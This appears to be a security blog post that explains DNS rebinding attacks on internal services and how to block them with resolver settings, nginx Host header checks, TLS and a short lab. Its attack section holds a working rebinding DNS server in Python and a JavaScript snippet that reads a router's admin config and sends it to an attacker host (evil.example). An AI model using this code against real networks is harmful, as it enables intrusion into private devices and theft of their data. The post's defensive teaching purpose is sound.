---
title: "DNS rebinding: when the browser attacks your internal network"
description: "The same-origin policy trusts the name, not the IP address: with a malicious DNS server, a web page can talk to routers, NAS devices, and local APIs. How rebinding works, how to simulate it, and how to block it with Unbound, dnsmasq, and Host header validation."
slug: "dns-rebinding-attacks"
date: 2026-11-17T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - DNS Security
    - Attacks
    - Hardening
    - Linux
keywords:
    - DNS rebinding
    - same-origin policy
    - Private Network Access
    - Unbound
    - dnsmasq
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "MDN - Same-origin policy"
    description: "How browsers define an origin (scheme, host, port) and what cross-origin pages are allowed to read."
    website: https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy
  - title: "RFC 1918 - Address Allocation for Private Internets"
    description: "The 10/8, 172.16/12, and 192.168/16 ranges that anti-rebinding defenses need to recognize."
    website: https://www.rfc-editor.org/rfc/rfc1918
  - title: "RFC 9110 - HTTP Semantics (Host header)"
    description: "The Host field, which servers can validate to reject requests carrying unexpected names."
    website: https://www.rfc-editor.org/rfc/rfc9110
  - title: "Unbound - unbound.conf (private-address)"
    description: "Official documentation for the private-address and private-domain options."
    website: https://nlnetlabs.nl/documentation/unbound/unbound.conf/
---

## Why it matters

Your home router, printer, NAS, Docker dashboard, or a dev API on `localhost`: plenty of internal
services are protected only by the assumption that they cannot be reached from the Internet. **DNS rebinding**
breaks that assumption. The attacker does not need to get past the firewall, because the **victim**
brings a web page inside for them, and that page, running in the browser, is already inside the network.

The target is not DNS itself, but the browser's trust model: the **same-origin policy** compares
the *name* (`scheme + host + port`), not the IP address. If the name changes where it points mid-flight,
the browser still treats everything as "same-origin".

## How it works

The attacker registers `evil.example` and controls its authoritative name server, which replies with a
very low TTL and different addresses depending on the request.

```mermaid
sequenceDiagram
    participant V as Victim browser
    participant R as Resolver
    participant A as Attacker DNS + web
    participant I as Internal service 192.168.1.1
    V->>R: A evil.example?
    R->>A: A evil.example?
    A-->>V: 203.0.113.10 (TTL 1)
    V->>A: GET / (loads JavaScript)
    Note over V: after the TTL the browser queries again
    V->>R: A evil.example?
    R->>A: A evil.example?
    A-->>V: 192.168.1.1 (TTL 1)
    V->>I: GET /admin (Host: evil.example)
    I-->>V: response readable by the script
    V->>A: sends the read data
```

As far as the browser is concerned, the `http://evil.example` origin never changed, so the script can **read**
the response (under CORS, a different origin would not be readable). Timing depends on the TTL and how
long the browser caches the resolution (*DNS pinning*):

$$T_{rebind} \approx \max(TTL_{attaccante},\ T_{pin},\ TTL_{minimo\ del\ resolver})$$

A low TTL alone is not enough: resolvers that enforce a minimum TTL (say, 60 s) or browsers that
pin the IP stretch out $T_{rebind}$, but do not eliminate it. That is why a real defense does not rely on timing.

## The attack

In a lab, you can reproduce this with a name server that alternates between two answers. Minimal example
with `dnslib` (only on a test network you control):

```python
from dnslib import DNSRecord, RR, A, QTYPE
from dnslib.server import DNSServer, BaseResolver

PUBLIC, INTERNAL = "203.0.113.10", "192.168.1.1"

class Rebind(BaseResolver):
    n = {}
    def resolve(self, req, handler):
        q = str(req.q.qname); c = self.n.get(q, 0); self.n[q] = c + 1
        ip = PUBLIC if c == 0 else INTERNAL   # public first, then internal
        r = req.reply()
        r.add_answer(RR(q, QTYPE.A, rdata=A(ip), ttl=1))
        return r

DNSServer(Rebind(), port=53).start()
```

The script served by the page then makes a request to its own hostname and forwards the result:

```javascript
setTimeout(async () => {
  const r = await fetch("/admin/config");        // now resolves to 192.168.1.1
  navigator.sendBeacon("https://evil.example/x", await r.text());
}, 3000);
```

The internal service sees `Host: evil.example` and, if it does not check it, replies just like it would
to any other client. Tools like `Singularity of Origin` automate this sequence; for defensive testing,
you just need to look at what hits the service:

```bash
sudo tcpdump -ni any 'tcp port 80 and host 192.168.1.1' -A | grep -i '^Host:'
```

## The defense

You defend at three layers: resolver, server, and browser.

**1. The resolver drops public answers pointing to private addresses.** With Unbound:

```yaml {hl_lines=[2,3,4,5,10]}
server:
    private-address: 10.0.0.0/8
    private-address: 172.16.0.0/12
    private-address: 192.168.0.0/16
    private-address: 127.0.0.0/8
    private-address: 169.254.0.0/16
    private-address: fd00::/8
    private-address: fe80::/10
    # exception: your legitimate internal zone
    private-domain: "corp.example"
```

With `dnsmasq`, the equivalent is:

```ini {hl_lines=[1,2]}
stop-dns-rebind
rebind-domain-ok=/corp.example/
```

**2. The internal service validates the `Host` header**, as RFC 9110 sensibly recommends: an unknown
hostname should not receive content. An nginx example:

```nginx {hl_lines=[2,3,4]}
server {
    listen 80 default_server;
    server_name _;
    return 421;               # Unrecognized Host
}
server {
    listen 80;
    server_name nas.corp.example;
    # ... actual configuration
}
```

**3. Always require authentication, even on the LAN**, and use HTTPS: a certificate for `nas.corp.example`
is not valid for `evil.example`, so rebinding fails during the TLS handshake. Modern browsers add
protections for requests from public sites to private networks (after dropping *Private Network Access*,
Chrome now asks the user for explicit permission via *Local Network Access*), but you should not rely
on them as your only line of defense.

## Lab

Goal: verify that the resolver blocks rebinding.

1. Start the example name server on a VM and point `evil.lab` to it using a delegation in your test resolver.
2. Query it twice: `dig @127.0.0.1 evil.lab +short` and repeat after 2 seconds.
3. Enable `private-address` in Unbound and repeat the test.

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>Without protection, the first answer is <code>203.0.113.10</code> and the second is <code>192.168.1.1</code>.
With <code>private-address</code> enabled, Unbound drops the second answer: <code>dig</code> returns
<code>SERVFAIL</code> or no <code>A</code> record, and the dropped address shows up in the logs.
To rule out false positives, add <code>private-domain: "evil.lab"</code> and verify that the internal
answer goes through again: that confirms the rule was actually doing its job.</p>
</details>
{{< /rawhtml >}}

## Conclusion

Rebinding does not break DNS or the browser: it exploits the fact that trust is tied to a mutable name
rather than an address. The defense is layered: the resolver filters public responses pointing to private IPs,
internal services validate `Host` and require authentication, and TLS binds the certificate to the name. Anyone
exposing even a web interface on `localhost` should treat it as if it were exposed to the Internet.

**Next in the series:** more on DNS in [DNS tunneling]({{< relref "post/dns-tunneling-detection" >}}) · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
